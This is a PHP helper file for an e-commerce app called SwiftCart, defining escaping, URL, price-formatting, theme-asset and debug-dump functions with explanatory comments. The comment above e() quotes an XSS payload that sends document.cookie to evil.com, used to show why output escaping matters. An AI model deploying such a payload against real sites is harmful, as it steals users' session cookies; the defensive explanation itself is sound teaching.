<?php
declare(strict_types=1);

/**
 * SwiftCart Global Helper Functions
 *
 * These four functions are used in every template.
 * They are intentionally global — no class, no namespace.
 * Short names because they are typed hundreds of times.
 */


// ── e() — ESCAPE OUTPUT ──────────────────────────────────────────────────────
//
// THE most important function in the entire codebase.
// Every single value printed in a template must go through e().
//
// WHY: Without escaping, a product named:
//   <script>document.location='https://evil.com?c='+document.cookie</script>
// would execute as real JavaScript in the browser and steal session cookies.
// This attack is called XSS — Cross-Site Scripting.
//
// htmlspecialchars() converts dangerous characters into safe HTML entities:
//   <  →  &lt;        (no longer opens an HTML tag)
//   >  →  &gt;
//   "  →  &quot;      (no longer breaks out of an attribute)
//   '  →  &#039;
//   &  →  &amp;
//
// ENT_QUOTES:  escape both single AND double quotes
// 'UTF-8':     treat the string as UTF-8 (required for ₹, emoji, non-Latin text)
//
// Usage in templates: <?= e($product->name)   (no closing tag needed in templates)
function e(mixed $value): string
{
    return htmlspecialchars((string) $value, ENT_QUOTES, 'UTF-8');
}


// ── url() — BUILD URLS ───────────────────────────────────────────────────────
//
// Builds an absolute URL from a relative path.
// Uses the 'app.url' config value so URLs work on any domain.
//
// WHY not just write href="/product/shoes"?
// A leading slash works on most setups, but breaks when SwiftCart is installed
// in a subfolder: yoursite.com/shop/ — then /product/shoes goes to the wrong place.
// Using the full base URL is always correct.
//
// Usage: url('product/blue-shoes') → 'http://127.0.0.1:8001/product/blue-shoes'
// url('') → 'http://127.0.0.1:8001' (homepage)

function url(string $path = ''): string
{
    $base = \Core\Config::get('app.url', '');

    // Trim slashes from both sides so we never get double slashes
// url('product') and url('/product') both produce the same result
    if ($path === '') {
        return rtrim($base, '/');
    }

    return rtrim($base, '/') . '/' . ltrim($path, '/');
}


// ── money() — FORMAT PRICES ──────────────────────────────────────────────────
//
// Formats a float as a readable price string with the store's currency symbol.
//
// WHY not just echo $price?
// 29.9 prints as "29.9" — not "₹29.90"
// 1000 prints as "1000" — not "₹1,000.00"
//
// number_format(): first arg = number, second = decimal places,
// third = decimal separator, fourth = thousands separator
//
// Usage: money(1299.9) → '₹1,299.90'

function money(float $amount): string
{
    $symbol = \Core\Config::get('store.currency_symbol', '₹');

    return $symbol . number_format($amount, 2, '.', ',');
}


// ── theme_asset() — RESOLVE THEME ASSET URL ─────────────────────────────────
//
// Builds a URL to a file inside the active theme's assets/ folder.
// Theme assets live in themes/{name}/assets/ — NOT in public/.
// The front controller intercepts /theme-assets/* requests and serves
// the file from the correct theme directory.
//
// Usage: theme_asset('css/theme.css')  → '/theme-assets/css/theme.css'
//        theme_asset('js/slider.js')   → '/theme-assets/js/slider.js'

function theme_asset(string $path): string
{
    return '/theme-assets/' . ltrim($path, '/');
}


// ── dd() — DUMP AND DIE ───────────────────────────────────────────────────────
//
// Debugging tool. Dumps any number of variables with formatting and stops execution.
// Named dd() because it is typed constantly during development.
//
// WHY die() after dumping?
// Without it, the page continues rendering below the dump — hard to read.
// die() stops everything immediately so you see only what you asked for.
//
// NEVER leave dd() in code you commit. It is a development-only tool.
// Usage: dd($product, $request->all(), $someArray)

function dd(mixed ...$vars): never
{
    echo '<pre
    style="background:#1e1e1e;color:#d4d4d4;padding:16px;margin:8px;border-radius:4px;font-size:13px;overflow:auto;">';

    foreach ($vars as $var) {
        var_dump($var);
        echo "\n";
    }

    echo '</pre>';
    die();
}